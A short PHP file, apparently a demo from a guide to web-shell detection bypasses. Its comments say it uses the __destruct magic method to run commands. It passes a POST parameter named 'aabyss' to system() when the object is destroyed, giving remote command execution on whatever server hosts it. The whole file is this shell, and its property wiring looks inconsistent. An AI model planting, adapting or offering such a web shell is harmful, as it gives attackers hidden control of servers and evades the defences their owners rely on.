<?php
// Demo for Guide 7.1 Single Class | 手册 7.1 单类绕过
// 利用 __destruct 魔术方法在对象销毁时执行命令
// 用法 Usage: POST aabyss=<command>
class Test
{
    public $_1='';
    function __destruct(){
        system("$this->a");
    }
}
$_2 = new Test;
$_2->$_1 = $_POST['aabyss'];
